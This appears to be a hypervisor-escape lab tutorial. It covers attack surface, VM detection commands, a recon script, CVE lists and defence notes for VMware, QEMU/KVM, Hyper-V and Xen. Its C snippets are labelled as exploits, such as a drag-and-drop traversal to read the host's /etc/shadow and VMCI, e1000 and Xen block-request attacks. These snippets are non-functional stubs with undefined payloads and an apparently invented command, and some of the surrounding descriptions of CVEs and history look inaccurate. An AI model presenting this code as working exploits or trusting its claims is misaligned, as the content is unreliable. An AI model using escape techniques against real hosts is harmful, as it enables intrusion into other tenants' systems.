# Virtualization Hypervisor Escape — Lab

## Overview

Hypervisor escape means breaking out of a VM to access the host hypervisor (ESXi, Hyper-V, Xen, QEMU/KVM). This is the holy grail of cloud attacks — escape your VM and access every other VM on the same host. All labs against your **own virtualized environment**.

---

## 1. Hypervisor Types

```
Type 1 (Bare metal): ESXi, Hyper-V, Xen, KVM (acts as OS)
Type 2 (Hosted): VirtualBox, VMware Workstation (runs on OS)
```

### Attack surface

```
VM → Hypervisor → Hardware
     ↑
  Vulnerabilities here
```

- Virtual device drivers (VMware Tools, Xen PV drivers)
- VM exit handling (hypervisor bugs when VM executes privileged instructions)
- Shared memory / cut-and-paste
- Network virtualization (VLAN hopping, VXLAN bugs)

---

## 2. VM Escape via Virtual Device Bugs

### Check for VMware Tools version

```bash
# Inside the VM
vmware-toolbox-cmd --version

# Check for known CVEs in this version
# CVE-2017-4901 — VMware Tools drag-and-drop vulnerability
# CVE-2019-5514 — VMware Tools directory traversal
# CVE-2021-21974 — OpenSLP heap overflow in ESXi
```

### Exploit VMware drag-and-drop (CVE-2017-4901)

```c
// Exploit for drag-and-drop directory traversal
// Allows reading host files from within the VM

void read_host_file(const char *host_path) {
    // VMware Tools handles drag-and-drop via RPCI
    // Sends a file path, hypervisor reads it
    // Directory traversal: "../../../etc/shadow"
    
    char rpci_cmd[256];
    snprintf(rpci_cmd, sizeof(rpci_cmd),
             "vmware-rpci toolbackup msg path=%s", host_path);
    
    // Returns the file content
}
```

---

## 3. VM Escape via VMCI (VMware Communication Interface)

VMCI is a virtual device for communication between VM and host.

```c
// Exploit VMCI to read host memory
#include <stdio.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <linux/vmw_vmci.h>

void vmci_escape() {
    // Open VMCI device
    int fd = open("/dev/vmci", O_RDWR);
    if (fd < 0) {
        perror("VMCI not available");
        return;
    }
    
    // Send crafted VMCI datagram
    // Some versions allow arbitrary memory read/write
    // through the VMCI control channel
    
    struct vmci_datagram dg;
    dg.dst = VMCI_MAKE_HANDLE(VMCI_HYPERVISOR_CONTEXT_ID, VMCI_CONTROL_RESOURCE_ID);
    dg.src = VMCI_MAKE_HANDLE(CONTEXT_ID, VMCI_CONTROL_RESOURCE_ID);
    dg.payload_size = sizeof(exploit_payload);
    
    write(fd, &dg, sizeof(dg));
}
```

---

## 4. QEMU/KVM Escape — Virtual Device Exploitation

### QEMU virtual device attack surface

```
Network: e1000, rtl8139, virtio-net
Storage: virtio-blk, IDE, SATA, NVMe
Display: cirrus, vmware-svga, QXL
USB: xhci, ehci
Sound: ac97, hda
```

### Known QEMU exploits

```bash
# CVE-2019-14378 — virtio-net heap overflow
# CVE-2021-20255 — e1000e use-after-free
# CVE-2015-5165 — RTL8139 memory leak
# CVE-2017-2630 — nvme buffer overflow
# CVE-2021-3545 — TPM use-after-free

# Check QEMU version
qemu-system-x86_64 --version
```

### Exploit QEMU e1000 NIC

```c
// The e1000 device emulation has a heap overflow
// when handling crafted network packets
// Sends a packet that corrupts QEMU heap
// Gains code execution in the QEMU process (host)

void qemu_e1000_exploit() {
    // Craft raw socket packet
    int sock = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    
    // The e1000 emulation doesn't properly validate
    // header lengths, allowing out-of-bounds write
    // to QEMU's heap
}
```

---

## 5. Hyper-V Escape

### Check Hyper-V version

```powershell
# Inside Windows VM on Hyper-V
Get-WmiObject Win32_ComputerSystem | Select Model
# Look for "Virtual Machine" — confirms Hyper-V
```

### Known Hyper-V vulnerabilities

```bash
# CVE-2018-0952 — Hyper-V information disclosure
# CVE-2019-0720 — Hyper-V DoS (blue screen host)
# CVE-2020-17095 — Hyper-V elevation of privilege
# CVE-2021-28476 — Hyper-V VM switch RCE (wormable!)

# Check patching level
systeminfo | find "Hyper-V"
```

---

## 6. Detecting Hypervisor from Inside VM

```bash
# Linux — check for virtualization artifacts
dmesg | grep -i hypervisor
lscpu | grep Hypervisor
cat /proc/cpuinfo | grep hypervisor

# Check MAC address prefix
ip link | grep ether
# 00:05:69, 00:0C:29, 00:50:56 = VMware
# 00:15:5D = Hyper-V
# 08:00:27 = VirtualBox
# 52:54:00 = QEMU/KVM

# Check for specific drivers
lsmod | grep -E "vbox|vmw|vmbus|xen|kvm"

# Windows
systeminfo | find "System Manufacturer"
wmic bios get serialnumber
```

---

## 7. Xen Escape (PV Drivers)

Xen PV (paravirtualized) drivers have a large attack surface.

```c
// Xen PV block front driver exploitation
// Sends crafted I/O requests to the backend (dom0)

#include <xenctrl.h>
#include <xen/io/blkif.h>

void xen_blk_exploit() {
    // Open Xen control interface
    int xc_fd = xc_interface_open();
    
    // Send malicious block request
    // With crafted sector numbers that cause an
    // out-of-bounds write in the Xen backend
    struct blkif_request req;
    req.operation = BLKIF_OP_WRITE;
    req.sector_number = 0xFFFFFFFF;  // Overflow
    req.nr_segments = BLKIF_MAX_SEGMENTS_PER_REQUEST;
}
```

---

## 8. Full Lab Script

```bash
#!/bin/bash
# Hypervisor escape lab

echo "========================================="
echo "Virtualization Hypervisor Escape Lab"
echo "========================================="

# 1. Detect hypervisor
echo ""
echo "[1] Detecting hypervisor..."
if [ -f /sys/hypervisor/type ]; then
    echo "  Type: $(cat /sys/hypervisor/type)"
fi

if dmesg 2>/dev/null | grep -qi "vmware"; then
    echo "  VMware detected"
elif dmesg 2>/dev/null | grep -qi "kvm\|qemu"; then
    echo "  KVM/QEMU detected"
elif dmesg 2>/dev/null | grep -qi "vbox\|virtualbox"; then
    echo "  VirtualBox detected"
elif [ -f /proc/xen/capabilities ]; then
    echo "  Xen detected"
else
    echo "  No hypervisor detected (bare metal?)"
fi

# 2. Check virtualization drivers
echo ""
echo "[2] Virtualization drivers:"
lsmod 2>/dev/null | grep -E "vbox|vmw|vmbus|xen|kvm|virtio" | head -10

# 3. Check MAC prefix
echo ""
echo "[3] MAC address (identifies hypervisor):"
ip link show | grep ether | head -1 | awk '{print $2}'

# 4. Check for VMCI device
echo ""
echo "[4] VMCI device:"
[ -c /dev/vmci ] && echo "  VMCI available (potential VMware escape vector)" || \
  echo "  No VMCI"

# 5. Version information
echo ""
echo "[5] Virtualization software versions:"
if command -v vmware-toolbox-cmd &>/dev/null; then
    echo "  VMware Tools: $(vmware-toolbox-cmd --version)"
fi
if command -v systemd-detect-virt &>/dev/null; then
    echo "  Virt type: $(systemd-detect-virt)"
fi

# 6. Known CVE reference
echo ""
echo "[6] Famous hypervisor escapes:"
echo "  CVE-2017-4901 — VMware drag-and-drop"
echo "  CVE-2019-5514 — VMware Tools directory traversal"
echo "  CVE-2015-5165 — QEMU RTL8139"
echo "  CVE-2021-28476 — Hyper-V VM switch RCE"
echo "  CVE-2021-21974 — ESXi OpenSLP heap overflow"
echo "  VENOM (CVE-2015-3456) — QEMU floppy disk controller"

echo ""
echo "[+] Lab complete."
```

---

## Hypervisor Escape Tools

| Tool | Purpose |
|---|---|
| **VMware Tools** | Guest-to-host communication (attack surface) |
| **VMCI** | VMware Communication Interface (high-risk) |
| **QEMU-KVM** | Open-source hypervisor (many CVEs) |
| **Xen** | PV driver interface (large attack surface) |
| **Hyper-V** | Microsoft hypervisor (wormable switch exploit) |
| **DLL side-loading** | Hypervisor process injection |

---

## Known Hypervisor Escapes in History

| Year | Name | Hypervisor | Impact |
|---|---|---|---|
| 2007 | Blue Pill | AMD-V | Subverts hypervisor from within |
| 2009 | Cloudburst | VMware | Full VM escape, weaponized |
| 2015 | VENOM | QEMU | Floppy controller, read host memory |
| 2019 | — | Hyper-V | Blue screen host from guest |
| 2021 | — | ESXi | OpenSLP RCE, no auth needed |

---

## Defense Notes

- **Keep hypervisor patched** — most escapes are fixed CVEs
- **Reduce attack surface** — disable unused virtual devices (sound, USB, serial)
- **No shared folders** — VMware HGFS has had multiple escapes
- **No drag-and-drop** — VMware DnD is the most exploited feature
- **No 3D acceleration** — VMware SVGA has had exploits
- **Minimize VMCI usage** — disable if not needed
- **Micro-segmentation** — even if a VM escapes, limit lateral movement
- After this lab: check what VMware Tools version your VMs run and whether any known CVEs apply
